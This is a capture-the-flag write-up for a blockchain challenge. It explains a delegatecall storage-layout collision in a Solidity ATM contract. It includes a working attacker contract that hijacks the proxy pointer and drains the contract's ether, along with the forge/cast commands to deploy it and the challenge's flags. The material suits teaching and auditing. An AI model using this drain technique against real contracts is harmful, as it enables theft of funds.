# PP Farming 2 — Blockchain (500 pts)

**Flag:** `SEKAI{pr0xie5_4r3_h4rD_2_3t4k3}`

## Challenge

> I fixed the issue. I think...

A sequel to PP Farming 1 (which had a classic reentrancy vulnerability). The handout is a 7z
AES-encrypted zip (`blockchain_pp-farming-2.zip`); the password is the PP Farming 1 flag
(`SEKAI{3Z_re3ntr4ncy_atTack5}`), unlocking two Solidity source files.

Win condition: make `isSolved()` return `true`.

```
isSolved() → address(this).balance == 0
```

The live `PerformancePointATM` is deployed with 10 ETH by the instancer. The player is given an
EOA private key and the ATM contract address.

## Recon

**Handout (after decryption):**

```
blockchain_pp-farming-2/
├── Deploy.s.sol          — Forge deployment script (deploys helper + ATM{value: 10 ether})
└── PerformancePointATM.sol — PerformancePointHelper + PerformancePointATM
```

**Baseline diff vs PP Farming 1:**

PP Farming 1 had a textbook CEI violation in `withdrawPP()`:
```solidity
// v1 — vulnerable
function withdrawPP() public {
    uint256 score = scores[msg.sender];
    require(score > 0, "Nothing to withdraw");
    (bool result,) = msg.sender.call{value: score}("");  // send BEFORE zero
    require(result, "Transfer failed");
    scores[msg.sender] = 0;                              // zero AFTER — too late
}
```

PP Farming 2 v2 changes:

1. Added a new contract `PerformancePointHelper` (a separate "proxy helper").
2. Added `noReentrancy` modifier with a `bool locked` guard (slot 2 in the ATM).
3. `withdrawPP()` now delegatecalls the helper's `processWithdrawal` — CEI is now correct
   (the `scores[msg.sender] = 0` happens after the delegatecall returns, which is fine because
   the reentrancy guard blocks re-entry).
4. Added a `fallback()` that delegatecalls `performancePointHelper` with raw calldata, blocking
   only the `processWithdrawal(address,uint256)` selector.

On the surface the reentrancy is closed. But a new bug was introduced.

**Storage layouts (the critical detail):**

| Slot | `PerformancePointATM` | `PerformancePointHelper` |
|------|----------------------|--------------------------|
| 0    | `scores` (mapping base) | `id_number` (uint256)  |
| 1    | `performancePointHelper` (address) | `atm` (address) |
| 2    | `locked` (bool)      | `helping` (bool)         |

## Vulnerability / key insight

### Delegatecall storage-layout collision — a general primer

`delegatecall` executes the *callee's* code but in the *caller's* storage context: reads and
writes go to the caller's slots, not the callee's. This is intentional for upgrade proxies,
where the proxy and its implementation are designed to share an identical slot layout.

When the layouts diverge, any write in the callee's function touches a different variable in the
caller's storage than the author intended. This class of bug is called a **storage-layout
collision**.

### The specific collision here

The ATM's `fallback()` delegatecalls whatever is stored in `performancePointHelper` (slot 1):

```solidity
fallback() external payable {
    address _impl = performancePointHelper;         // reads ATM slot 1
    bytes4 selector = msg.sig;
    bytes4 initSelector = bytes4(keccak256("processWithdrawal(address,uint256)"));
    require(selector != initSelector, "processWithdrawal blocked");

    assembly {
        let ptr := mload(0x40)
        calldatacopy(ptr, 0, calldatasize())
        let success := delegatecall(gas(), _impl, ptr, calldatasize(), 0, 0)
        // ...
    }
}
```

Any selector *other than* `processWithdrawal` is forwarded to the helper via delegatecall.

`PerformancePointHelper.setATM` writes slot 1 in the *helper's* layout (`atm`):

```solidity
function setATM(address _atm) public {
    atm = _atm;   // writes to slot 1 in HELPER layout
}
```

If `setATM(X)` is called **on the ATM** (not the helper), the ATM has no such function — the
call falls through to `fallback()`. The fallback checks that the selector is not
`processWithdrawal` — it is not — so it delegatecalls the real helper with the `setATM(X)`
calldata. Now `setATM` executes in the **ATM's** storage context, writing slot 1 — but slot 1
in the ATM layout is `performancePointHelper`.

Result: **`ATM.performancePointHelper` is overwritten with X.**

Any subsequent call through the ATM fallback will then delegatecall X instead of the original
helper. If X is an attacker-controlled contract, the attacker's code runs in the ATM's
storage/value context (`address(this)` = ATM, `address(this).balance` = ATM's 10 ETH).

### Why `recipient` must be `immutable`

Inside the attacker's `drain()` function, we need to reference the player's address to send ETH
to. If that address is stored as a normal storage variable (e.g. `address recipient` at slot 0),
then in the delegatecall context the EVM reads slot 0 of the **ATM's** storage, which is the
`scores` mapping base pointer — effectively 0. The drain would send to `address(0)`.

Using `immutable` bakes the recipient address directly into the contract's *bytecode* at
deployment (via `CODECOPY`). It is not stored in any slot; the EVM reads it from code, not
storage. Bytecode is not affected by delegatecall's context switch, so the correct player
address is always used regardless of which contract's storage the function runs in.

## Exploitation

### Step 1 — Write `Attacker.sol`

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IATM {
    function setATM(address) external;
    function drain() external;
    function isSolved() external view returns (bool);
}

contract Attacker {
    // immutable: baked into bytecode, not storage → survives delegatecall
    address public immutable recipient;

    constructor(address _r) { recipient = _r; }

    // Called via delegatecall in ATM's context.
    // address(this) == ATM; address(this).balance == ATM's 10 ETH.
    function drain() external {
        (bool ok,) = recipient.call{value: address(this).balance}("");
        require(ok, "drain send failed");
    }

    function pwn(address atm) external {
        // Step A: call setATM(this) on ATM
        //   → ATM.fallback() → delegatecall helper.setATM(this) in ATM storage
        //   → writes slot1 of ATM = performancePointHelper = address(this)
        IATM(atm).setATM(address(this));

        // Step B: call drain() on ATM
        //   → ATM.fallback() → delegatecall this.drain() in ATM storage/balance context
        //   → sends address(this).balance (= ATM's 10 ETH) to immutable recipient
        IATM(atm).drain();
    }
}
```

### Step 2 — Deploy and execute

```bash
export RPC_URL="https://eth.chals.sekai.team/<instance-id>/main"
export PLAYER_PK="0xe96baaa10aebdadf3872450bd14fee17f195cf74dd6514eca95fc95ea6d4e534"
export PLAYER_ADDR="$(cast wallet address --private-key $PLAYER_PK)"
export ATM="0x9dEF37ada842e0B7D61F3ADb0b0F0de38C52440b"

# Deploy Attacker — player address is the immutable recipient
forge create Attacker \
  --constructor-args "$PLAYER_ADDR" \
  --rpc-url "$RPC_URL" \
  --private-key "$PLAYER_PK"
# ↳ note the deployed address as $ATTACKER

export ATTACKER="<deployed address from above>"

# Execute the two-step drain atomically via pwn()
cast send "$ATTACKER" "pwn(address)" "$ATM" \
  --rpc-url "$RPC_URL" \
  --private-key "$PLAYER_PK"

# Verify
cast call "$ATM" "isSolved()" --rpc-url "$RPC_URL"
# → 0x0000...0001 (true)
```

### What happens on-chain

| Call | EVM path | Storage effect |
|------|----------|----------------|
| `ATM.setATM(attacker)` | no match → `fallback()` → `delegatecall(helper, setATM(attacker))` | ATM slot 1 (`performancePointHelper`) ← `attacker` |
| `ATM.drain()` | no match → `fallback()` → `delegatecall(attacker, drain())` | ATM balance ← 0; player receives 10 ETH |

### Live run result

```
ATM.balance:                10000000000000000000 → 0
ATM.performancePointHelper: 0xE6b7…8Ed0          → 0x9b21…8113  (= attacker, confirms collision)
ATM.isSolved():             false                 → true
```

Flag revealed by the instancer: `SEKAI{pr0xie5_4r3_h4rD_2_3t4k3}`

## Flag + lesson

`SEKAI{pr0xie5_4r3_h4rD_2_3t4k3}`

Adding a reentrancy guard is not enough when a delegatecall proxy is in play. The ATM's
`fallback()` acted as an open-proxy that forwarded *any* selector (except one explicitly
blocked) to the helper contract via `delegatecall`. Because the helper's `setATM` and the ATM's
`performancePointHelper` both live at storage slot 1, calling `setATM` through the ATM fallback
mutated the ATM's own proxy pointer — a classic storage-layout collision. The exploit then
redirected all subsequent delegatecalls to attacker-controlled code, which drained the contract.
General lesson: every function exposed on a delegatecall target is implicitly a function on the
proxy too, with full write access to the proxy's storage. The layouts must match exactly, and
state-mutating functions on the implementation that were not meant to be callable through the
proxy should be blocked at the fallback level — or removed entirely.
